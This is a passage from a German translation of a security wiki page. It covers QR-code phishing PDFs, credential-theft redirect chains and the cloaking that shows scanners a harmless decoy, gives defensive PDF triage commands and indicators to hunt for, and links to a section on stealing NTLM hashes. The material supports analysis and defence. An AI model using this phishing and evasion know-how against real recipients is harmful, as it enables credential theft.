Ein PDF braucht keinen Exploit, um nützlich zu sein. Aktuelle Kampagnen platzieren einen **QR-Code oder gewöhnlichen Link** in einem harmlos wirkenden Dokument, leiten die Browsersitzung an den E-Mail-Sicherheitskontrollen vorbei und personalisieren das Ziel anhand der Empfängeradresse. Microsoft dokumentierte PDFs aus dem Jahr 2025, deren QR-Code-URLs für jeden Empfänger eindeutig waren und zu einer Infrastruktur für den Diebstahl von RaccoonO365-Anmeldedaten führten; Eine parallele Angriffskette nutzte IP- und Umgebungsprüfungen, um ausgewählten Besuchern einen JavaScript-/MSI-Pfad, Scannern oder nicht zugelassenen Clients dagegen ein harmloses PDF auszuliefern.<sup>[[10]](#references)</sup>

Untersuchen Sie sowohl PDF-Aktionen als auch gerenderte QR-Codes. Ein QR-Code kann als Vektorgrafik statt als extrahierbares Bild vorliegen. Rasterisieren Sie daher jede Seite und extrahieren Sie außerdem eingebettete Bilder:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Untersuchen Sie entschlüsselte Ziele und Weiterleitungen von einem isolierten Analysesystem aus, ohne sich anzumelden. Nützliche Merkmale für die Suche sind PDFs, die ausschließlich einen QR-Code und nahezu leere E-Mail-Nachrichten enthalten, die in einem Abfrageparameter eingebettete E-Mail-Adresse des Empfängers, mehrere Weiterleitungen über seriöse Hosting-Anbieter und unterschiedliche Inhalte je nach IP-Adresse, Geolokalisierung, Cookies, Referrer oder User-Agent. Vergleichen Sie Anfragen mit kontrollierten Profilen, da ein einzelner Sandbox-Abruf möglicherweise nur die Täuschdatei erhält.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Windows-Dateien zum Stehlen von NTLM-Hashes

Lesen Sie die Seite über **Orte zum Stehlen von NTLM-Anmeldedaten**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HTB Job – LibreOffice-Makro → IIS-Webshell → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine-Kampagne: Ein ausgeklügelter Phishing-Angriff auf US-Unternehmen](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: Die Nachverfolgung der Taktiken von Dropping Elephant anhand einer Loader-Kette mit China-Thema](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Die TypeLib kapern – Neue COM-Persistenztechnik (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAI-Loader liefert eine Reihe von Infostealern aus](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Steganografie (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Prozess-Hollowing (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Ausführung über vertrauenswürdige Entwicklertools: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console für den Erstzugriff und zur Umgehung von Sicherheitsmaßnahmen](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – Bedrohungsakteure nutzen die Steuersaison für steuerbezogene Phishing-Kampagnen](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587-Bereitstellungskette und Antino-Backdoor](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs – BITTER erweitert sein Arsenal mit PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn – ftp-Befehl](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS – Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn – Benutzerdefinierter Aktionstyp 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn – Optionen zur Verarbeitung der Rückgabe von benutzerdefinierten Aktionen](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin – Gorbag: Orks an der Grenze (Whitepaper)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research – Gorbag: Orks an der Grenze sammeln Informationen aus der Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
